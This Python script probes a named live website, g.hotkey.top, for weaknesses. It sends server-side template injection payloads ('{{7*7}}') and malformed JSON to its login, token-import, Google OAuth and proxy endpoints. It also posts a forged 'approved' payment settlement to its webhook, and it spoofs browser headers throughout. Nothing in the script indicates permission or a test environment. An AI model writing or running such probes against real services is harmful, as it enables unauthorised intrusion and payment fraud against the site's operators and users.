import json, time, urllib.request, urllib.error

BASE = 'https://g.hotkey.top'
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'

def call(path, data=None, method=None, raw=None, extra=None, to=25):
    h = {'Origin': BASE, 'Referer': BASE + '/', 'User-Agent': UA,
         'Accept': 'application/json, text/plain, */*'}
    if data is not None or raw is not None:
        h['Content-Type'] = 'application/json'
    if extra:
        h.update(extra)
    body = None
    if raw is not None:
        body = raw.encode(); method = method or 'POST'
    elif data is not None:
        body = json.dumps(data).encode(); method = method or 'POST'
    req = urllib.request.Request(BASE + path, data=body, headers=h, method=method or 'GET')
    try:
        r = urllib.request.urlopen(req, timeout=to)
        return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, 'ERR ' + repr(e)[:200]

def show(tag, r):
    st, b = r
    print('%-42s -> %s len=%d | %s' % (tag, st, len(b), b[:420].replace('\n', ' ')), flush=True)

t0 = time.time()
G = ['/api/turnstile-config', '/api/announcement/latest', '/api/announcements',
     '/api/auth/google/url', '/api/auth/google/url?redirect_uri=' + BASE + '/',
     '/api/session', '/api/me', '/api/webhooks/bgg/settlement', '/api/webhook-settings',
     '/api/announcement/latest?x=%7B%7B7*7%7D%7D']
for p in G:
    show('GET ' + p, call(p)); time.sleep(0.6)

POSTS = [
    ('import invalid', '/api/accounts/import-tokens', None, 'xx{{7*7}}'),
    ('import {}', '/api/accounts/import-tokens', {}, None),
    ('import tpl text', '/api/accounts/import-tokens', {'text': '{{7*7}}'}, None),
    ('import text obj', '/api/accounts/import-tokens', {'text': {'refresh_token': 'x'}}, None),
    ('import text arr', '/api/accounts/import-tokens', {'text': ['a']}, None),
    ('import text null', '/api/accounts/import-tokens', {'text': None}, None),
    ('import line', '/api/accounts/import-tokens', {'text': '1//0abc\n'}, None),
    ('import line3', '/api/accounts/import-tokens', {'text': '1//0abc\nu@x.com----pw----1//0abc\n'}, None),
    ('import json-in-text', '/api/accounts/import-tokens', {'text': '{"refresh_token":"{{7*7}}","client_id":"a","client_secret":"b"}'}, None),
    ('import flat fields', '/api/accounts/import-tokens', {'refresh_token': '{{7*7}}', 'client_id': 'x', 'client_secret': 'y'}, None),
    ('import on_existing tpl', '/api/accounts/import-tokens', {'text': '{{7*7}}', 'on_existing': '{{7*7}}'}, None),
    ('login tpl user', '/api/login', {'username': '{{7*7}}', 'password': 'x'}, None),
    ('login tpl pass', '/api/login', {'username': 'admin', 'password': '{{7*7}}'}, None),
    ('login user obj', '/api/login', {'username': {'a': 1}, 'password': 'x'}, None),
    ('login raw tpl', '/api/login', None, '{{7*7}}'),
    ('login turnstile tpl', '/api/login', {'username': 'admin', 'password': 'x', 'turnstile_token': '{{7*7}}'}, None),
    ('google exchange tpl', '/api/auth/google/exchange', {'code': '{{7*7}}', 'state': 'x'}, None),
    ('google exchange {}', '/api/auth/google/exchange', {}, None),
    ('google exchange obj', '/api/auth/google/exchange', {'code': {'a': 1}}, None),
    ('bgg webhook tpl', '/api/webhooks/bgg/settlement', {'external_id': 'ssti1', 'bgg_member_id': '1', 'amount': 0.01, 'status': 'approved', 'message': '{{7*7}}'}, None),
    ('bgg webhook {}', '/api/webhooks/bgg/settlement', {}, None),
    ('domains import {}', '/api/domains/import', {}, None),
    ('proxies import {}', '/api/proxies/import', {}, None),
    ('proxies check {}', '/api/proxies/check', {}, None),
    ('gemini-test {}', '/api/gemini-test', {}, None),
]
for tag, path, data, raw in POSTS:
    show('POST ' + tag, call(path, data=data, raw=raw)); time.sleep(0.6)

print('DONE %.1fs' % (time.time() - t0))
